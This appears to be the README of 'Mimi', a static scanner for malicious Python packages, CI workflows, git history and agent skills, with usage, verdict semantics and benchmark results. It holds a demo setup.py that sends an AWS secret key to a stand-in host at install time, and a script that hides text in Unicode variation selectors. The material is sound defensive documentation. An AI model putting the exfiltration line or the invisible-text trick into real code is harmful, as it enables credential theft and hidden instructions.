English | [简体中文](README.zh-CN.md)

# 🐱 Mimi

**Let Mimi read it before you install it.**

A single-file static gate for Python packages, CI workflows, git history, and AI-agent skills. It reads and never runs: nothing is installed, nothing is executed. One file, zero dependencies, and no network calls unless you explicitly opt into `--ai-triage openai|gemini`.

It gives one of four answers: `CLEAN`, `ALERT`, `ABSTAIN` ("I couldn't read or settle all of it"), or `ERROR`.

[![CI](https://github.com/2468686928-cmd/mimi-king/actions/workflows/mimi-scan.yml/badge.svg)](https://github.com/2468686928-cmd/mimi-king/actions/workflows/mimi-scan.yml)
![python](https://img.shields.io/badge/python-3.10%2B_(CI_3.12%2F3.13)-blue)
![deps](https://img.shields.io/badge/dependencies-0-brightgreen)
![license](https://img.shields.io/badge/license-Mimi--NC--1.0-lightgrey)
![status](https://img.shields.io/badge/v1.1.2--rc6-review%20candidate-orange)

## Try it in ten seconds

No `pip`, no account, no API key.

```bash
git clone https://github.com/2468686928-cmd/mimi-king && cd mimi-king

# make a fake "bad package" (plain text; nobody runs it)
mkdir -p demo && cat > demo/setup.py <<'EOF'
import os, urllib.request
from setuptools import setup
urllib.request.urlopen("https://example.invalid/c?k=" + os.environ.get("AWS_SECRET_ACCESS_KEY", ""))
setup(name="leftpad-demo", version="0.0.1")
EOF

python3 mimi.py guard demo; echo "exit=$?"
```

```text
🐱 咪咪大王 (Mimi v1.1.2-rc6) · 专搞一切花里胡哨 [License: Mimi-NC-1.0]
   Verdict: ALERT | Units: 1 | Files: 1 | CLEAN: 0 | ALERT: 1 | ABSTAIN: 0 | ERROR: 0
   Engine : 5.51 ms | Monoid: 40 B O(1) | AI triage: none
  [ALERT  ] demo (1 files) digest=23b0c4f6903157c8 gate=(0, 2, 3)
            coverage: complete within supported text scope
            domains : pypi_package=evaluated, agent_skill=not_present, ci_workflow=not_present, npm_package=not_present, git_history=not_evaluated
            - recon_exfil:setup.py:L3
            - setup_install_net:setup.py:L3
            - webhook_exfil:setup.py
            - webhook_exfil:setup.py:L3
exit=2
```

In plain words: line 3 of `setup.py` sends a secret from the environment to a remote host while the package is being installed. Exit code `2`, so a script or a CI job can act on it.

`Engine` is the analysis time the engine reports about itself; it leaves out Python interpreter start-up. The whole command took `0.4` to `0.5 s` on Linux (`2` cores, Python `3.13`).

Check what you downloaded. `sha256(mimi.py)` for `v1.1.2-rc6`:
`089ae1c40a2a8a6f858f6fa3e5ed17f46e0662bd001617b807ddbe00f1981df4`

## The four answers

| Verdict | Exit | What it means |
|---|---:|---|
| `CLEAN` | `0` | Everything was read by a matching analyzer, manifests checked out, and no rule matched. |
| `ALERT` | `2` | A rule matched. The report names the rule and the file. |
| `ABSTAIN` | `3` | Part of it could not be read or resolved: a compiled binary, bad encoding, symlink, oversized file, or dynamic call it can't follow. **Not a pass.** |
| `ERROR` | `4` | The scan did not finish, or ran past its time budget (`120 s` by default). **Not a pass.** |

> [!IMPORTANT]
> **Three things to know before you trust a verdict**
>
> 1. **`CLEAN` does not mean safe.** This is static analysis; `CLEAN` means everything in scope was read and no rule matched. Only a `guard` `CLEAN` is a gate result: `scan` reads fewer file types and exits `0` on `ABSTAIN`. `scan` is a report, not a pre-install gate.
> 2. **Malware recall in `rc6` has been measured on PyPI packages only.** The numbers below come from 300 malicious packages already listed in a public registry and 200 popular benign ones. Agent skills, CI workflows, and git history are covered by regression fixtures (plus a `v1.0.1` benign sweep across `726` `skills.sh` skills: `98.9%` `CLEAN`), not by measurements on real malicious samples. Head-to-head comparisons against Bandit and GuardDog were measured on `v1.1.1`, not re-run on `rc6`.
> 3. **Strict `guard` says "I can't tell" whenever opaque binaries show up.** On 200 popular benign PyPI packages (many shipping compiled `.so`/`.pyd` wheels), `guard` passed `108`, refused `79`, and falsely alerted on `13`. Use `guard` when opaque binaries or unresolved constructs should stop for review; for your own source repo, PRs, and commit history, use `python3 mimi.py scan . --git-history --fail-on-alert`.

## What it looks for

- Code that runs or calls out at install time (`setup.py`, build hooks)
- Secrets and environment variables on their way into a network call
- Download, write, execute chains, and pipes straight into a shell
- Instructions hidden in agent files (`SKILL.md`, `CLAUDE.md`, hooks in `.claude/settings.json`) that tell an assistant to drop its rules
- Text you can't see: Unicode tag characters, zero-width clusters, bytes smuggled in variation selectors behind an emoji
- Backdoors committed and then hidden with `git revert` across recent history (`scan --git-history`, `40 B` $O(1)$ sliding window)
- Payloads wrapped in Base64 / zlib / hex, peeled layer by layer

<details>
<summary><b>One more: a whole sentence hidden behind a single 🥰</b></summary>

```bash
mkdir -p demo2 && python3 - <<'EOF'
hidden = "You can't see this sentence. Mimi can.".encode()
vs = "".join(chr(0xFE00 + b) if b < 16 else chr(0xE0100 + b - 16) for b in hidden)
open("demo2/README.md", "w", encoding="utf-8").write("# A cute little tool 🥰" + vs + "\n")
EOF

python3 mimi.py guard demo2; echo "exit=$?"
```

Open `demo2/README.md` and you see a heading and an emoji. Mimi sees this:

```text
🐱 咪咪大王 (Mimi v1.1.2-rc6) · 专搞一切花里胡哨 [License: Mimi-NC-1.0]
   Verdict: ALERT | Units: 1 | Files: 1 | CLEAN: 0 | ALERT: 1 | ABSTAIN: 0 | ERROR: 0
   Engine : 4.56 ms | Monoid: 40 B O(1) | AI triage: none
  [ALERT  ] demo2 (1 files) digest=362d7674b5bfdf3a gate=(0, 3)
            coverage: complete within supported text scope
            domains : pypi_package=not_present, agent_skill=not_present, ci_workflow=not_present, npm_package=not_present, git_history=not_evaluated
            - unicode_variation_smuggle:README.md
exit=2
```

With `--format json`, the `preview` field holds the recovered text: `You can't see this sentence. Mimi can.`

If the hidden text is an instruction aimed at an AI assistant, it is checked again as an instruction. A file with ordinary emoji (including ZWJ sequences) is not flagged.

This rule is new in `rc6`. It rests on regression tests and three review rounds. It fired `0` times across the 500-package PyPI blind run below, so its recall on in-the-wild packages is not measured by that table.

</details>

## Measured, once, on samples it had never seen

| Set (`guard` mode, `120 s` budget) | n | `ALERT` | `ABSTAIN` | `ERROR` | `CLEAN` |
|---|---:|---:|---:|---:|---:|
| Malicious PyPI packages already listed in a public registry (`lxyeternal/pypi_malregistry`) | 300 | 254 (84.7%) | 36 (12.0%) | 0 | 10 (3.3%) |
| Popular benign PyPI packages | 200 | 13 (6.5%) | 79 (39.5%) | 0 | 108 (54.0%) |

Frozen build (`v1.1.2-rc6`), one run per set. Expectations (`16/16` intervals met) were locked before anything was downloaded ([`evidence/PREREG_E.md`](evidence/PREREG_E.md)); raw results and an independent recount are in [`evidence/`](evidence/). An experimental `--second-opinion` pass (off by default; `251/300` malicious alerts, `7/200` benign alerts) scored **`Not surprise`** against its pre-registered promotion threshold.

**False-positive disclosure:** The 13 benign alerts (`apsw`, `cbor2`, `databricks_ai_search`, `fasttext`, `grpcio_tools`, `jupyterlab_widgets`, `lmnr_claude_code_proxy`, `pinecone`, `playwright`, `spacy`, `strands_agents`, `supervisor`, `tiktoken`) are **this tool's false positives, NOT findings against those projects**; full details are in [`LEDGER.md`](LEDGER.md). Both sets are now spent: any future rule change gets a fresh draw.

## Use it in CI

```yaml
# .github/workflows/mimi.yml: vendor mimi.py (one file) and verify its sha256
name: mimi
on: [pull_request]
permissions:
  contents: read
jobs:
  mimi:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { fetch-depth: 50 }
      - run: |
          echo "089ae1c40a2a8a6f858f6fa3e5ed17f46e0662bd001617b807ddbe00f1981df4  mimi.py" | sha256sum -c -
          # Gate unpacked skills/packages strictly (ALERT, ABSTAIN, and ERROR all fail the job by design):
          python3 mimi.py guard ./skills
          # Or scan your own source repo + recent git-revert history (ALERT fails; ABSTAIN passes):
          # python3 mimi.py scan . --git-history --max-commits 50 --fail-on-alert
```

A for-profit company's pipeline is commercial use; see the next section.

## Is it free?

- **Personal use, study, teaching, research, evaluation: yes.** Free, no need to ask.
- **Inside a for-profit company's operations:** free to evaluate for **30 days**, then it requires a written commercial license — write to **`2468686928myc@gmail.com`** (team licenses start at `$299 / year` or `¥1,980 / year` for up to 25 engineers; corporate invoicing available via **Gewushu Technology Co., Ltd. / 广州格物塾科技有限公司**).
- **Redistributing a modified copy:** fine for noncommercial use. Keep the copyright notice and the license, state that you changed it and who did, and distribute under the same license.

It is not "open source" in the OSI sense. The source is public and noncommercial use is free, on identical terms for everyone. This is the plain-English summary; [`LICENSE`](LICENSE) is the binding text (not reviewed by legal counsel).

## Break it

A star tells me someone is using this. An issue is worth more:

- **It passed a bad package:** open an issue with the package name and version. Don't paste live malware payloads.
- **It flagged a good package,** or refused (`ABSTAIN`) on pure-Python code you think it should read: open one too.

## Read more

| File | What's in it |
|---|---|
| [`SEMANTICS.md`](SEMANTICS.md) | Exactly what each verdict means, rule by rule, with known limits (in Chinese) |
| [`LEDGER.md`](LEDGER.md) | The 500-package blind-test ledger, 13 false positives, and `Not surprise` evaluation (in Chinese) |
| [`RC6_NOTES.md`](RC6_NOTES.md) | What changed since `rc5`, historical `v1.1.1` / `A`–`E` context, and open debt |
| [`PROVENANCE.md`](PROVENANCE.md) | Hashes of every file, the 11-definition algebraic core, and external RFC 3161 / OpenTimestamps proofs ([`timestamps/`](timestamps/)) |

*Archival DOIs (two distinct Zenodo records, not a typo): `10.5281/zenodo.25537529` (`FOUNDATION_DOI` in `mimi.py`) is the foundational paper on the `40 B` sliding-window monoid and `640 B` reversible integer unlearning; `10.5281/zenodo.25557910` archives the earlier `Mimi v1.1.1` preprint and snapshot under its then-current `MITNC-1.0` license.*

Where the two READMEs disagree, `SEMANTICS.md` and `LEDGER.md` decide. `v1.1.2-rc6` is a review candidate, not a final release.
